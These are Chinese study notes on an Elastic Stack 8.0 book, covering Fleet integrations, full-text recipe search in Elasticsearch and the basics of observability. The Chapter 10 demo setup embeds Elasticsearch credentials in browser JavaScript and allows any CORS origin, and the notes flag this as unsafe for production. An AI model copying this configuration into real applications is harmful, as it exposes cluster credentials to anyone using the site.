1. 给 `Linux webservers` policy 添加一个新 integration → 从列表选 **Nginx**
2. **启用日志采集** —— 日志默认应写入 **`/var/log/nginx/*`**
3. **启用服务器指标采集** —— 本配置中指标应在 **`http://localhost/server-status`** 暴露；在 **advanced options** 设置里配置 server status path
4. 点 **Save integration** → 到 **Dashboards** 查看数据。打开 **`[Logs Nginx] Overview`** dashboard 查看 access 与 error 日志活动

> [!note] 运维能力（p287）
> **Elastic Agent 可在 Fleet 界面内轻松管理**：**有新版本时可远程升级 agent**；管理员也可用该界面**从 Fleet 注销（unenroll）agent**。

> [!info] 建议复习原书图表：第 284 页 - 图 9.8 Creating a new agent policy on Fleet；图 9.9 The Assign new agent policy page；第 285 页 - 图 9.10 System integration configuration for logs and metrics；图 9.11 System metrics dashboard displaying the collected metrics；第 286 页 - 图 9.12 Nginx integration settings；第 287 页 - 图 9.13 Nginx logs overview dashboard
> 核心结论：**"建 policy → 加 integration → 分配给 agent"** 是 Fleet 的标准三步；**integration 自带 dashboard 自动加载**，这正是 Beats 时代 `xxx setup --dashboards` 的自动化升级版。

#### 9.9 Summary（p288）

> [!question] 第 9 章自测
> 1. 三层 web 应用要采集哪 4 类数据？为什么接入数据源是"迭代过程"？
> 2. 接入新数据源的 4 个常见挑战？
> 3. Beats 的两个主要缺口？分别由什么解决？
> 4. Elastic Agent 在 8.0 包含哪些组件？Endpoint Security 的两项能力？osquery 是什么？
> 5. Fleet 由哪两个组件构成？各自职责？Fleet Server 是什么的特殊模式？监听哪个端口？
> 6. Fleet 架构中的三条数据流？
> 7. agent policy 是什么？standalone 与 Fleet 托管两种模式下 policy 从哪来？
> 8. policy 可按哪 3 个因素给主机分组？Fleet 还能怎么用 policy 降低风险？
> 9. 没有可用 integration 时怎么办？
> 10. 为什么 Fleet 要求 ES 开启安全？必须开启哪 3 项？8.0 出厂默认如何？
> 11. Fleet Server 的安装命令参数？普通 Agent 的注册命令参数？自签名证书要加什么标志？
> 12. `ssl.verification_mode: none` 的作用与风险？

---

## Section 3：构建解决方案（p310）

> [!abstract] 本篇主线（p310）
> 关注**由 Elastic Stack 各组件驱动的实用且真实世界的用例**。三个主要领域：**搜索体验**、**应用与基础设施的可观测性**、**Elastic Stack 上的安全分析**。
> 学完本篇，你应能为这三个用例**创建并架构强大的解决方案**。

---

### 第 10 章 Building Search Experiences Using the Elastic Stack（p291）

> [!abstract] 本章主线
> ES 的核心是一个**全文搜索引擎**，具备高速索引与查询海量数据的能力。**搜索被认为是广泛的应用与用例中用户体验的必备核心环节**。
> 本章从零开始讲**怎么用 ES 构建好的搜索功能**：关键的自由文本搜索概念（**text analysis 与 ranking/scoring**），以及 **autocompletion、faceted searching** 等搜索特性；章末**在一个大型食谱集合上把这些整合起来实现搜索功能**。

> [!tip] 本章覆盖（p292）
> - Full-text search concepts（text analysis、term/phrase matching、filtered/faceted searching）
> - Returning results relevant to your users
> - Implementing common search features（autocomplete、search term suggestions、paginating results）

**搜索的两种形态**（p292）：

1. **最显眼的形式** —— 网站或 app 上的**搜索框**，让用户**用最少的努力**从（通常非常大的）数据仓中找到相关内容
2. **更隐蔽、在幕后工作的形式** —— 作为**推荐引擎**的一部分（如用户可能喜欢的产品），或**在地图上找符合某些条件的点**（如**评分 4 星以上且当前营业中的餐厅**）

#### 10.1 Technical requirements（p292）

- 需要一个**本地运行的 ES 集群**。
- 代码：`https://github.com/PacktPublishing/Getting-Started-with-Elastic-Stack-8.0/tree/main/Chapter10`

**加载食谱数据集**（`Chapter10/dataset`）：

```bash
# 1. recipe-template.json —— 该数据集的 ES 索引模板（含 schema/mapping）
# 2. 加载模板（按提示输入 ES URL、用户名、密码）
./load.sh

# 3. 更新 logstash-recipes.conf 的 elasticsearch output 块凭据后灌数据
logstash-8.0.0/bin/logstash -f logstash-recipes.conf < recipes.json

# 4. 确认数据
GET recipes/_search
```

**配置 Recipe Search Service 演示应用**（p293）：

```javascript
// 编辑 Chapter10/recipe-search-service/js/elasticsearch.js
const ES_URL = "https://<Your Elasticsearch Host>"
const ES_CREDS = "<username>:<password>"
```

```yaml
# 加到 elasticsearch.yml 并重启 ES 才能生效
http.cors.enabled: true
http.cors.allow-origin: "*"
http.cors.allow-methods : OPTIONS, HEAD, GET, POST
http.cors.allow-headers: "*"
```

在浏览器打开 `recipe-search-service` 目录下的 `index.html` 即可看到应用运行。

> [!warning] 安全警告（p294 Note，原书明确提醒）
> **不要在生产或可公开访问的环境中使用的这段代码。**
> 按最佳实践，**应使用一个后端 API 层来代理从前端到 ES 的调用**，并额外考虑**认证、请求限流与配额**。
> **这个演示应用会把 ES 凭据暴露给前端应用与最终用户。**

#### 10.2 An introduction to full-text searching（p294）

**term-level 查询 vs full-text 查询**（p294，核心对比）：

| | term-level queries | **full-text queries** |
|---|---|---|
| 作用字段 | **keyword 字段** | **text 字段** |
| 语义 | **精确匹配** | **相关性有多好** |
| 适用 | **你精确知道要找什么** | **用户不知道确切值** |
| 参考 | `https://www.elastic.co/guide/en/elasticsearch/reference/8.0/term-level-queries.html` | `https://www.elastic.co/guide/en/elasticsearch/reference/8.0/full-text-queries.html` |

```json
// term-level：检索一位或多位作者写的所有食谱
GET recipes/_search
{
  "query": {
    "terms": {
      "author": [
        "Staff",
        "Jim Mar"
      ]
    }
  }
}
```

→ 约 **800** 条命中（作者字段精确匹配）。

**为什么需要全文搜索**（p295）：

- 用户在食谱搜索 app 上可能想找 **chicken pie** 或 **tomato soup**，但**不知道确切的值**。
- **搜索文本是一个更复杂的过程，因为你要回答的问题不是"是否找到精确匹配"，而是"这个匹配与输入的契合度有多好/有多相关"。**
- 例：用户搜 `tomato soup`，你可能想返回 **`tomato stew`、`vegetable soup`、`tomatillo soup`** 作为相关命中。
- **全文搜索还需要考虑文本的语言学特征**：搜 `melted butter` 应返回含 **`melting butter`** 和 **`melt butter`** 的命中。

```json
GET recipes/_search
{
  "_source": ["title"],
  "query": {
    "match": {
      "title": "chicken pie"
    }
  }
}
```

→ ES 会匹配索引中 `title` 字段里任何对 `chicken pie` 的引用，并返回**按自动计算的 score 排序**的结果列表。

> [!info] 建议复习原书图表：第 296 页 - 图 10.1 Search results for "chicken pie"
> 核心结论：**全文搜索返回的是"按 score 排序的相关结果列表"，而不是"命中/不命中"的布尔结果**——这是它与 term 查询最本质的区别。

#### 10.3 Analyzing text for a search（p297）

> [!note] 代价（p297）
> **ES 索引中所有 `text` 字段在索引时都会被分析（analyzed）**。因此 **text 字段相比 keyword、date 等字段带来更高的性能与内存开销**。

**核心命题**：**全文搜索的工作原理是分析文档中的文本以优化其用于检索**。**通过分析文本，可以从非结构化数据中推导出结构，使其更高效地被查询。**

**文本分析的两个主要过程**（必背）：

| 过程 | 作用 |
|---|---|
| **Tokenization（分词）** | 把文本**切分成更小的块，称为 tokens**。多数情况下一个 token 对应**一个单词**，但这**取决于所用语言与该字段的用例**。内置 tokenizer 清单：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/analysis-tokenizers.html` |
| **Normalization（归一化）** | 把 token **转换成更标准化的形式**，以**提升匹配到的命中数量**，同时**返回相关结果**。可**过滤掉不必要的字符**、**统一大小写**、**对词做 stemming（词干提取）** |

**用 `_analyze` API 观察 standard tokenizer**（p297-298）：

```json
POST _analyze
{
  "tokenizer": "standard",
  "text": ["To start melting butter, add 10g of butter into a heat-proof bowl and MICROWAVE on medium for 10 seconds before transferring to the cake pan!"]
}
```

→ **注意：任何标点或非字母数字字符都会从结果 token 流中被移除。**

> [!info] 建议复习原书图表：第 298 页 - 图 10.2 Token stream for sample text
> 核心结论：**standard tokenizer 只做切分 + 去标点，不做小写化、不做词干化** —— 这是理解"为什么还需要 analyzer"的关键对照。

**为什么光有 tokenization 不够**（p299）：

- 例：**`chicken pot pie`** 一旦被分词就能匹配输入 `chicken pie`，这是个好的开始，**但文本仍非常接近其原始形式**。
- token 里**大小写混杂**；`melting`、`transferring` 用的是**现在进行时**，而用户可能用**现在时或祈使形式** `melt`、`transfer`。
- **这正是 normalization 重要的地方**：例如 normalization 会把 **`melting` → `melt`**、**`MICROWAVE` → `microwave`**。

**Analyzer 的组成**（p299，必背）：
**一个 analyzer 本质上实现了 tokenization 与 normalization 的组合，使用 character filters、tokenizers 和 token filters 三类组件。**

- 内置 analyzer 清单：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/analysis-analyzers.html`
- **若内置 analyzer 不满足需求，也可以创建自定义 analyzer。**

**standard analyzer**（p299）：

```json
POST _analyze
{
  "analyzer": "standard",
  "text": ["To start melting butter, add 10g of butter into a heat-proof bowl and MICROWAVE on medium for 10 seconds before transferring to the cake pan!"]
}
```

→ 所有 token **都变成小写**，并且**标点与非字母数字字符被移除**。

**english analyzer（语言专属）**（p300-301）：

```json
POST _analyze
{
  "analyzer": "english",
  "text": ["To start melting butter, add 10g of butter into a heat-proof bowl and MICROWAVE on medium for 10 seconds before transferring to the cake pan!"]
}
```

→ **english analyzer 在转换输入上要激进得多**：
- **停用词 `to`、`and`、`into`、`for` 被移除**（因为它们**不影响搜索相关性**）
- **`melting` 被词干化为 `melt`**、`seconds` 被词干化为 `second`，以提升匹配

> [!note] 语言专属 analyzer 清单：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/analysis-lang-analyzer.html`
>
> **关键对称性（p300，必背）**：**在 text 字段上搜索时，ES 会对输入文本施加同样的 tokenization 与 normalization 过程**，再去索引中找匹配。
> → 这解释了为什么**索引时与查询时必须使用一致的 analyzer**，否则匹配会失败。

#### 10.4 Running searches（p300）

**一旦你正确映射了 text 字段（考虑了 analyzer 需求等），搜索数据就很容易。最简单的起步是 `match` 查询。**

```json
POST recipes/_search
{
  "_source": [ "title" ],
  "query": { "match": { "title": "chicken pot pie" } }
}
```

> [!warning] 默认 OR 的问题（p301）
> 结果里出现了 **`"Instant Pot Chicken Stock"`**、**`"One-Pot Chicken and Chorizo"`** 这类标题 —— 它们**与搜索词有一定相关性，但不是 pie 食谱**。
> **原因：`match` 查询默认对匹配到的 term 执行 OR 操作。**

**加 `"operator": "and"` 提升精确度**（p301）：

```json
POST recipes/_search
{
  "_source": [ "title" ],
  "query": { "match": {
      "title": {
        "query": "chicken pot pie",
        "operator": "and"
      }
    } }
}
```

→ 结果数量**大幅减少**，且**都包含 `chicken`、`pot`、`pie` 三个词**。

> [!note] precision / recall 权衡（p302，必背）
> 这个调整**以提升精确度（precision）为代价降低了召回率（recall，即返回的命中数）**。
> **根据你的用例，你可能需要在 precision 与 recall 之间做权衡**，以构建合适的用户体验。

**`fuzziness` —— 容错拼写错误**（p302）：

```json
POST recipes/_search
{
  "_source": [ "title" ],
  "query": {
    "match": {
      "title": {
        "query": "chikcen pot pie",
        "fuzziness": 1,
        "operator": "and"
      }
    }
  }
}
```

> [!note] `fuzziness` 语义（p302）
> **控制匹配到的词的最大编辑距离（edit distance）**。例：输入 `chikcen` 到期望输入 `chicken` 的**编辑距离为 1**；把 `fuzziness` 设为 1，就能在有拼写错误的情况下继续匹配到 chicken 食谱。
> **`fuzziness` 也可设为 `AUTO`** —— **根据所涉词项的长度自动推导编辑距离**。

**`minimum_should_match` —— 比 `and` 更细粒度**（p303）：

```json
POST recipes/_search
{
  "_source": [ "title" ],
  "query": {
    "match": {
      "title": {
        "query": "cjicken pot pie salad",
        "fuzziness": 1,
        "minimum_should_match": 3
      }
    }
  }
}
```

→ 仍能看到 chicken pot pie 的相关结果，以及 **`"Potato, Leek, and Pea Pot Pie with Spinach-Arugula Salad"`** 这类**比之前好得多的匹配**。

> [!note] 为什么比 `and` 好
> **`and` 要求全部词项都匹配**；`minimum_should_match: 3` **只要求 4 个词里匹配 3 个** —— 在"容忍噪声词"与"保证相关性"之间取得更平滑的控制。

**`multi_match` —— 跨多字段匹配**（p303-304）：

> 单个字段往往**不包含你要找的所有词项或引用**。例：搜 **`tea cakes`** 时**只匹配 `title` 字段可能得不到最好的结果**（这不是一道常见的菜名）→ **用 multi-match 把 `description` 等字段也纳入以提升 recall**。

```json
POST recipes/_search
{
  "_source": [ "title", "description" ],
  "query": {
    "multi_match": {
      "query": "tea cakes",
      "fields": ["title", "description"],
      "minimum_should_match": 2
    }
  }
}
```

**用 `^` 做字段加权（boosting）**（p304，必背）：

> **多字段匹配时，常需要在相关性与排序上给某些字段更高的重要性**。
> **`^` 符号可用于 boost 一个字段**，从而**抬高该命中的计算得分**。**`_score` 值越高，在返回结果列表中排得越靠前**。
> **boosting 与 scoring 特性允许你操纵结果集中某条命中的排名。**
>
> **排序需求由具体用例驱动**：**电商用例**可能希望**按"有货且最近的门店"排得更靠前**；**食谱搜索用例**可能希望**根据 title 字段是否含匹配来提升得分**。

```json
POST recipes/_search
{
  "_source": [ "title", "description" ],
  "query": {
    "multi_match": {
      "query": "tea cakes",
      "fields": ["title^5", "description"],
      "minimum_should_match": 2
    }
  }
}
```

> 上例：**若词项出现在 `title` 字段，则该命中被加权 5 倍**（相对于出现在 `description`）。

> [!note] 与 `match` 一致（p305）
> **`multi_match` 查询同样支持 `fuzziness` 和 `minimum_should_match` 等附加选项。**

**`match_phrase` —— 当词序重要时**（p305）：

> **`match` 查询作用于字段中的各个独立 term，与这些 term 在字段中的顺序无关**。
> 例：输入 `carrot cake`，你**不一定**想看到 `chocolate cake with carrot garnish` 被返回。
> **如果输入中 term 的顺序重要，应使用 `match_phrase` 查询。**

```json
POST recipes/_search
{
  "_source": [ "title", "description" ],
  "query": {
    "match_phrase": {
      "title": {
        "query": "carrot cake"
      }
    }
  }
}
```

→ 只会看到 `title` 字段中 **`carrot` 与 `cake` 以正确顺序出现**的结果。

#### 10.5 Implementing features to improve the search experience（p305）

> [!abstract] 本节主线
> **构建强大的搜索体验意味着让用户轻松、无缝地快速找到与其相关的信息。** 以下特性**构建在标准搜索框应用之上**以改善体验。

##### 10.5.1 Autocompleting search queries（p306）

**作用**：用户在输入时**获得提示，告诉他们可能在找什么**。例：用户开始输入 `chicken`，可以展示**一批以 chicken 为前缀的选项**，帮他们快速收窄到想要的内容。

**ES 用 `completion` 字段类型提供开箱即用的自动补全能力。**

**索引 mapping**（p306-307）：

```json
PUT recipes/_mapping
{
  "properties": {
    "title": {
        "type": "text",
        "fields": {
          "keyword": {
            "type": "keyword"
          },
          "suggestion": {
            "type": "completion",
            "analyzer": "english",
            "preserve_separators": false,
            "preserve_position_increments": false,
            "max_input_length": 50
          }
        },
        "analyzer": "english"
      }
  }
}
```

> [!note] 一个 `title` 字段被映射成三个字段（p307，必背）
> | 字段 | 类型 | 用途 |
> |---|---|---|
> | **`title`**（root） | `text` | **全文搜索** |
> | **`title.keyword`** | `keyword` | **聚合与 term 过滤** |
> | **`title.suggestion`** | **`completion`** | **自动补全建议** |
>
> 这就是典型的 **multi-field** 用法：一份数据在 ES 里以多种方式被索引，服务于不同查询需求。

**查询建议**（p307）：

```json
POST recipes/_search
{
  "_source": [ "title.suggestion" ],
  "suggest": {
    "recipe-suggest": {
      "prefix": "carro",
      "completion": {
        "field": "title.suggestion",
        "size": 10,
        "skip_duplicates": true,
        "fuzzy": {
          "fuzziness": "AUTO"
        }
      }
    }
  }
}
```

- **`prefix`** —— 用户输入的前缀（本例 `carro`）
- **`size`** —— 返回多少条建议
- **`skip_duplicates`** —— 去重
- **`fuzzy.fuzziness: AUTO`** —— 自动推导编辑距离，容忍拼写错误

> [!info] 建议复习原书图表：第 306 页 - 图 10.4 Autocompletion suggestions for recipes with the prefix "chicken"；第 308 页 - 图 10.5 Autocompletion suggestions for "carr"
> 核心结论：**`completion` 是专为此场景设计的数据结构（内存中的 FST），不是普通的 match 查询**——这就是为什么自动补全能"边打字边出结果"。

##### 10.5.2 Suggesting search terms for queries（p308）

**问题**：**有些搜索查询返回的结果不太相关或没有意义** —— 可能是因为**输入在索引里找不到很好的匹配**，也可能是**查询本身有错误**。

**原书示例**（p309）：搜索词 **`chocken`** 在索引里找不到有意义的匹配（**假设关闭了 fuzzy 搜索**），但**用户可能其实是想搜 `chicken`**。
**虽然此时 fuzzy 查询能提升 recall（并返回蛋糕的结果），但它确实会影响查询的 precision。**

**更好的解法**：**告诉用户没有找到结果，并给出更好的搜索建议**。用户可以自己决定是否要看 `chicken sandwich` 的结果 —— 从而得到**精确且相关**的结果。

**实现（term suggester）**（p309-310）：

```json
POST recipes/_search
{
  "suggest": {
    "suggestion": {
      "text": "ceke",
      "term": {
        "field": "title"
      }
    }
  }
}
```

→ 如预期，**正确的词 `cake` 作为第一选项被建议出来**，并附带其他一些潜在匹配。

> [!note] 应用层策略（p309）
> **应用可以选择只在"查询没有返回满意结果"时才去取建议** —— 这样既不影响正常路径的性能，又能在失败时救场。
> Suggester 完整文档：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/search-suggesters.html`

> [!info] 建议复习原书图表：第 309 页 - 图 10.6 Suggesting "chicken sandwich" as an alternative query to "chocken sandwhich"；图 10.7 Search results for "chicken sandwich"；第 310 页 - 图 10.8 Suggested terms for "ceke"
> 核心结论：**completion suggester（自动补全，边打边提示）与 term suggester（搜索词纠错，"你是不是想找…"）是两个不同的东西**——前者用 `completion` 字段，后者用 `term` suggester 直接在目标字段上算。

##### 10.5.3 Using filters to narrow down search results（p311）

**动机**：多数情况下用户期望输入搜索词就立刻看到最相关的结果；**但在某些情况下，能够控制并微调查询的参数很重要**。例：**找某位特定作者（如 Staff）写的食谱**时，用户应该能把它定义为一个过滤器。

**按作者过滤**：

```json
POST recipes/_search
{
  "query": {
    "bool": {
      "must": [
        { "match": { "title": "chicken" } },
        { "term":  { "author": { "value": "Staff" } } }
      ]
    }
  }
}
```

**再加数值范围过滤（最低评分 ≥ 4）**（p312-313）：

```json
POST recipes/_search
{
  "query": {
    "bool": {
      "must": [
        { "match": { "title": "chicken" } },
        { "term":  { "author": { "value": "Staff" } } },
        { "range": { "rating.ratingValue": { "gte": 4 } } }
      ]
    }
  }
}
```

> [!info] 建议复习原书图表：第 311 页 - 图 10.9 Filtering search results by an author；第 312 页 - 图 10.10 Showing recipes written by "Staff" with a rating of at least 4
> 核心结论：**faceted search（分面搜索）的实现 = `bool.must` 里叠加 `match`（全文） + `term`（精确分面） + `range`（区间分面）**。这就是电商/内容站左侧那排筛选器的后端形态。

##### 10.5.4 Paginating large result sets（p314）

**为什么需要分页**（p314，3 条）：

1. **减少每次搜索请求返回给客户端/应用的数据量（命中数）** —— **返回大结果集会对应用和搜索引擎都产生性能影响**
2. **通过只返回有限量的数据提升应用的可读性**
3. **仍允许用户在需要时查看那些排名不够高、未进入默认返回数量的结果**

> [!info] 建议复习原书图表：第 314 页 - 图 10.11 Moving between pages using the Previous and Next buttons；第 315 页 - 图 10.12 Controlling the number of results per page
> 核心结论：示例中**为演示用了 page size = 1**；**通常还应允许用户控制每页结果数**。

**实现：用 `from` 与 `size`**（p315）。**若每页 10 条，下面这个请求显示第 2 页的结果**：

```json
POST recipes/_search
{
  "from": 10,
  "size": 10,
  "query": {
    "bool": {
      "must": [
        { "match": { "title": "chicken" } }
      ]
    }
  }
}
```

> [!note] 分页公式
> **`from = (page - 1) * size`**。第 2 页、每页 10 条 → `from: 10`。

##### 10.5.5 Ordering search results（p316）

- **多数情况下，用户关心的是最相关的搜索结果（由给定命中的 `_score` 字段表示）**。**ES 默认会把结果按分数最高的排在最前面。**
- **但某些用例可能有不同的排序需求**：食谱搜索用户可能想**先看评分最高的食谱**；电商用户可能想**先看最便宜的商品**。

**按评分升序排序**（p316-317）：

```json
POST recipes/_search
{
  "from": 0,
  "size": 10,
  "sort": [
    { "rating.ratingValue": { "order": "asc" } }
  ],
  "query": {
    "bool": {
      "must": [ { "match": { "title": "pie" } } ]
    }
  }
}
```

**按标题字母序（降序）排序**（p318）：

```json
POST recipes-new/_search
{
  "from": 0,
  "size": 10,
  "sort": [
    { "title.keyword": { "order": "desc" } }
  ],
  "query": {
    "bool": {
      "must": [ { "match": { "title": "pie" } } ]
    }
  }
}
```

> [!warning] 两个易错点（p317-318）
> 1. **按评分排序时示例用了 `"order": "asc"`**，但正文说"highest-rated result shown first" —— **若要最高分在前应为 `desc`**。原书截图（图 10.13）标题为 "Recipes ordered by rating"，**正文描述与示例代码的排序方向不一致，属原文矛盾**。
> 2. **按标题排序必须用 `title.keyword` 而不是 `title`** —— 因为 **`text` 字段被分析过、无法用于排序/聚合**。这正是 10.5.1 里为什么要保留 `.keyword` 子字段。
> 3. 第二个示例查询的是 **`recipes-new`** 索引，而本章其余示例都用 **`recipes`** —— 原书此处索引名不一致，疑为笔误。

**示例应用支持的 4 种排序选项**（p318）：

1. **Relevance**（**默认选中**）
2. **食谱 rating 字段的值**
3. **食谱标题升序**
4. **食谱标题降序**

##### 10.5.6 Putting it all together to implement recipe search functionality（p319）

**Recipe Search Service 演示应用**用 **vanilla JavaScript** 实现了本章讨论的全部特性。可用它来做：

- 从示例数据集中搜索你喜欢的食谱
- 用**高级搜索面板**尝试应用过滤器
- 观察**自动补全建议**
- **故意输入一个带拼写错误的词**，观察查询建议特性
- 在结果的不同页面之间移动

**`elasticsearch.js` 中的关键函数**（p319，必背）：

| 函数 | 作用 |
|---|---|
| **`search()`** | **构建并运行针对 ES 的搜索查询**。它**取搜索框中的用户输入**，并决定**任何附加过滤器、分页与排序选项**如何应用到请求体 |
| **`retrieveTerms()`** | **在 ES 索引上运行聚合**以填充网页上的 UI 组件。用于**填充高级搜索选项面板里的 Authors 下拉框** |
| **`getAutoCompletionOptions()`** | **在用户停止输入半秒后触发**。用**搜索框中的当前输入**取回查询建议，帮助用户快速找到想要的东西 |
| **`paginate()`** | 处理**任何翻页事件**（由 UI 上的 Previous / Next 按钮触发） |
| **`runESRequest()`** | **对 ES 集群发起 HTTP 请求**（给定请求路径与 body）。被各需要与集群交互的函数复用 |

> [!warning] 原书的生产建议（p319）
> 示例应用**为便于理解而没有使用客户端库或框架**。
> **在生产环境中，强烈建议使用官方 ES 客户端库**来抽象掉到集群的 HTTP 调用；**使用 React 或 Vue 等框架**也能减少处理常见用户交互所需的复杂前端代码。
> 官方客户端清单：`https://www.elastic.co/guide/en/elasticsearch/client/index.html`

#### 10.6 Summary（p320）

> [!question] 第 10 章自测
> 1. term-level 查询 vs full-text 查询：作用字段、语义、适用场景？
> 2. 文本分析的两个主要过程？`standard` tokenizer 与 `standard` analyzer 的产物差异？
> 3. `english` analyzer 相比 `standard` 多了什么？举 2 个例子。
> 4. 为什么索引时与查询时必须使用一致的 analyzer？
> 5. `match` 默认是什么运算？怎么改成 AND？precision 与 recall 怎么权衡？
> 6. `fuzziness: 1` 与 `AUTO` 的区别？`minimum_should_match` 相比 `operator: and` 好在哪？
> 7. `multi_match` 解决什么问题？`title^5` 是什么意思？
> 8. `match` 与 `match_phrase` 的区别？举 `carrot cake` 的例子。
> 9. 自动补全用哪个字段类型？本章 `title` 字段被映射成哪三个字段、各自用途？
> 10. completion suggester 与 term suggester 分别解决什么问题？各用哪个 API 参数？
> 11. faceted search 用 `bool.must` 叠加哪三类查询实现？
> 12. 分页用哪两个参数？第 2 页、每页 10 条时 `from` 是多少？为什么要分页（3 条）？
> 13. 为什么按标题排序要用 `title.keyword`？
> 14. 演示应用的 5 个关键 JS 函数？为什么生产环境要用官方客户端库？

---

### 第 11 章 Observing Applications and Infrastructure Using the Elastic Stack（p322）

> [!abstract] 本章主线
> 现代 IT 环境由**多个组件**构成，每个由不同的底层技术驱动。**在生产中运行 IT 业务是一项高风险工作**，**SRE（Site Reliability Engineer）**承担着保持环境正常运行的重要角色。
> 本章探讨**在 Elastic Stack 上为环境构建可观测性能力的核心要求**，以及如何**接入并使用这些数据**来构建用例，帮助 SRE 团队**快速识别、理解并解决影响其环境的问题**。

> [!tip] 本章覆盖（p322）
> - Core concepts and requirements for observability solutions
> - Monitoring hosts and infrastructure（含 cloud-native 与 multi-cloud）
> - Observing your software workloads and application performance
> - Monitoring the uptime and availability of your services
> - Putting it all together to build your observability capability

**现代 IT 环境的三个观察及其对 SRE 的含义**（p321-322，必背）：

| 观察 | 数据 / 含义 |
|---|---|
| **1. 用户与客户对服务可靠性与可用性有极高期望** | **在线业务因全球覆盖，通常被期望永远可用**。提供 **99.9% 可用性 SLA** 的公司，**每年允许的停机时间只有 8.7 小时** —— **勉强 1 个工作日**。对 SRE 而言：**没有多少时间可以浪费在检测与修复问题上** |
| **2. 现代环境高度复杂、活动部件众多** | 应用常由**多种技术栈与组件**驱动。**解耦独立组件**使你能**精细化地扩展、升级与优化功能**。对 SRE 而言：**监控并掌握一个组件的健康、性能与内部状态并非易事** |
| **3. 很难理解环境中问题的严重性与普遍程度** | **故障并不总是二元的**，可能在**罕见与异常情况下**才触发。**生产环境被持续部署**，且**用户可能在使用你应用的不同版本/构建**（取决于地理位置、profile、或他们启用了哪些特性）—— 这让情况更复杂。对 SRE 团队而言：**必须采取数据驱动的方式去发现问题，并理解与排定环境中问题的优先级** |

#### 11.1 Technical requirements（p323）

- 代码：`https://github.com/PacktPublishing/Getting-Started-with-Elastic-Stack-8.0/tree/main/Chapter11`
- 本章**建立在第 10 章配置的 Recipe Search Service 示例之上**。

> [!note] 架构演进（p323，重要对比）
> - **第 10 章**：演示应用**直接与 ES 通信**，把 ES 作为搜索功能的后端。
> - **第 11 章**：演示应用**由一个前端 web 界面 + 一个与 ES 交互的后端 API server 组成**。**本章前半部分用这个架构展示可观测性功能。**

**配置要求**（p323-324）：

1. 除第 10 章的 web server 主机外，**还需安装一个 Elastic APM Server 实例**用于 APM 用例。安装配置见：`https://www.elastic.co/guide/en/apm/guide/8.0/getting-started-apm-server.html`
2. 在 web server 主机上用本章更新后的代码配置 Recipe Search Service 前端应用：

```bash
sudo cp -r Getting-Started-with-Elastic-Stack-8.0/Chapter11/recipe-search-service/* /var/www/elastic-stack-server
sudo systemctl restart nginx
```

3. **运行 API Server 组件需要 Python 3.8**

> [!warning] Note（p324）
> **在下一节配置好 API server 之前，搜索功能不会正常工作。**

> [!info] 建议复习原书图表：第 323 页 - 图 11.1 Architecture for the Recipe Search Service demo app；第 324 页 - 图 11.2 Architecture for the Recipe Search Service demo app running on Kubernetes
> 核心结论：**本章后半部分把 Recipe Search Service 部署为 Kubernetes 上的容器化应用**——同一套应用，两种部署形态，正好用来对比"主机级可观测"与"平台级可观测"。

**后半部分（K8s）的配置要求**（p325）：

1. 供应一个**至少 2 GB 可分配内存**的 Kubernetes 集群。本书用 **GCP 上的 GKE**；可自选发行版（并按需修改代码文件）。GKE 建集群：`https://cloud.google.com/kubernetes-engine/docs/how-to/creating-a-zonal-cluster`
2. 演示应用的 Docker 镜像已提供；若想从零构建自己的镜像，需在本机安装 Docker：`https://docs.docker.com/get-docker/`
3. 安装 **kubectl** 与集群交互：`https://kubernetes.io/docs/tasks/tools/`

#### 11.2 An introduction to observability（p325）

**Monitoring 的传统做法**：团队一般想**盯住最关键的环境**，以了解系统是否按预期运行。这通常通过**定义一组要从系统采集的数据点**来理解系统运行所处的状态。**指标能指示故障或错误何时发生**；然后工程师分析代码、数据与配置以理解并修复问题。

**为什么现代系统更复杂、更动态**（p325）：现代架构常采取**高度功能化的问题解决方式**。举例：

- 团队可能**选一个关系型数据库来持久化符合 ACID 的事务**，同时**利用 ES 在同一数据集之上提供自由文本搜索能力**。
- **组件之间也彼此解耦**，给团队更好的杠杆去**扩展、升级与创新，而不影响用户体验**。例：**用 Kafka 这类消息队列/流平台来处理从关系库到 ES 的数据同步** —— 这意味着**承载事务数据的关系库可以独立于全文搜索组件演进**。

> [!note] 本质（p326）
> **通过把复杂性构建进架构，企业可以提升开发者生产力、特性交付速度（feature velocity）与创新能力**，从而为客户交付更优越、更有竞争力的服务。

**Observability 与 Monitoring 的关系**（p326，必背）：

| | Monitoring | **Observability** |
|---|---|---|
| 能力 | **告诉你一个服务宕机了或处于错误状态** | **让团队能通过"向数据提问"来主动调试并理解错误** |
| 是否需预定义 | 需预定义要采集哪些数据点 | **无需为调查预先定义确切的数据点** |
| 范围 | 关键环境 | **对业务的每个栈、每一层构建深度可见性，并能关联与拼接相关事件与组件** |

**实施健壮的 monitoring 与 observability 后，团队能做到**（p326，4 条）：

1. **快速检测问题**（outage、服务降级、bug 等），跨**涉及多个独立组件与服务的复杂架构** —— 即 **Mean Time to Detection（MTTD，平均检测时间）**
2. **快速理解并调试影响环境的问题**，从而减少解决 outage 所需时间 —— **Mean Time to Resolution（MTTR，平均解决时间）**
3. **理解环境中发生错误的前兆或领先指标**，采取更数据驱动的故障监控方式
4. **描绘环境持续变化的图景**（如理解一次变更或补丁发布的后果，或理解新的/未预见的用户行为）

> [!note] 观察系统的四个主要方面（p326）
> **logs、metrics、traces、user experience monitoring**。

##### 11.2.1 Metrics（p326）

- **Metrics 是时间点上的数值**，衡量系统或组件的重要方面。
- **通常按定义的间隔采集并被聚合**，以理解相关健康与性能指标**随时间的变化**。

**电商示例**（p326）：前端 + 后端服务。

- 从**后端 web server** 采集的指标可指示**向 eCommerce API 发出的请求数**，或**成功（HTTP 2xx）与失败（非 2xx/3xx）响应数**。
- 从**支付处理服务**专门采集的指标还可指示**已处理交易数**，以及**交易金额的平均值与总和随时间的变化**。

```json
{
  "@timestamp": "2021-09-24T05:00:00Z",
  "service.name": "payment-processor",
  "type": "metric",
  "service.version": "17.0.1",
  "transactions.completed": "3213",
  "transactions.failed": "23",
  "transactions.incomplete": "4",
  "transactions.average_amount": "35.12"
}
```

> [!note] 价值（p327）
> **能够把用户从前端到后端组件的旅程关联起来**，使团队能确保用户**顺畅地浏览、选择并购买**其电商商店中的商品。

##### 11.2.2 Logs（p327）

- **日志记录系统或组件产生的离散的、时间点上的事件**。
- 由于日志是**应用逻辑的产物**，它们**提供有用的应用上下文以及系统的关联状态**。
